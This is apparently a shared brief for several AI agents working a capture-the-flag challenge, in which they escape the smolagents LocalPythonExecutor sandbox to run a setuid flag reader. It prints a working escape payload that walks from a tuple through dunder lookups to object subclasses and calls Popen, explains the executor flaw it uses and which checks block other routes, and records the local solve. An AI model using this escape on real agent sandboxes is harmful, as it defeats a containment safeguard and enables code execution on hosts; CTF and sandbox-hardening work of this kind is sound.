# BRIEF — smolagents-old (misc, 753pts, 6 solves) — shared context for 5 leaf agents

ROOT = /Users/joaopanizzutti/Documents/homodeus/ctf/yccyber-bspw-2026
CH   = $ROOT/challenges/smolagents-old        (kit/, work/, payloads/, RESULT.md, README.md)
Lanes write ONLY to $CH/work/lanes/<your-lane>.md plus files under $CH/payloads/ or $CH/work/<lane>/.
Never edit another lane's file. Never edit RESULT.md (the coordinator does that).
Read $ROOT/briefs/_ENV.md first: docker must always be `--platform linux/amd64`; long jobs with nohup+poll.

## Challenge
smolagents==1.14.0 (unmodified PyPI). `CodeAgent` + `LocalPythonExecutor(additional_authorized_imports=[])`.
Protocol: ONE line of `base64 -w0` Python per connection; the program is the agent's single code action.
Win = real OS code execution as the unprivileged user running `/readflag` (setuid root; /flag is 0400 root).
Kit = $CH/kit/smolagents-old/{Dockerfile,server.py,runner.py,readflag.c,README.md}. Image already built: `ctf-smolagents-old`.

## State already established (do not redo, build on it)
- LOCAL SOLVED. `challenges/smolagents-old/work/evidence.txt` shows `flag{LOCALTEST}` returned over TCP
  port 13137 from container `nostalgic_hofstadter` (still running: `docker ps | grep 13137`).
- Payload `payloads/01-popen.py`:
      t = ()
      a = type(t).__getattribute__(t, '__class__')
      o = type(a).__getattribute__(a, '__base__')
      hits = [c for c in o.__subclasses__() if 'Popen' in str(c)]
      hits[0](['/readflag'])
- Mechanism: `evaluate_attribute` blocks dunders, but `evaluate_call` resolves `obj.attr(...)` with a raw
  getattr (local_python_executor.py ~line 713-718), so a dunder is reachable as the direct call target.
  `_check_return` blocks ModuleType and module __dict__/__globals__, so `os.system`/`__import__` are dead ends.
- REMOTE BLOCKED (platform, not payload): `PUT /api/v2/integrations/challs/<id>/instance` now returns
  400 `{"kind":"badInstancerError","data":{"message":"Failed to start instance"}}` for EVERY challenge,
  including shell-warmup (18 solves). Verified 11:2x UTC. So the instancer is down for everyone, not slot
  contention (no team instance is running: scan of all 32 challenges shows status stopped).
  Correct start route is PUT (no body needed). `scripts/ycc.py start` falls through to POST, which 404s
  badEndpoint and hides the real error. Status: GET same path. Stop: DELETE same path.
- Local replay of the payload through the socket, today:
      printf '%s\n' "$(base64 < payloads/01-popen.py | tr -d '\n')" | nc 127.0.0.1 13137

## Rules for every lane
- Evidence on disk as you go: exact commands + exact output in your lane md. No claim without a command.
- Any negative claim ("blocked", "not reachable") needs a second, simpler method before you call it negative.
- Do not print credentials. Do not touch other challenges' containers or stop others' processes.
- Docker: `--platform linux/amd64`. Never let a bash call sit longer than ~8 minutes.
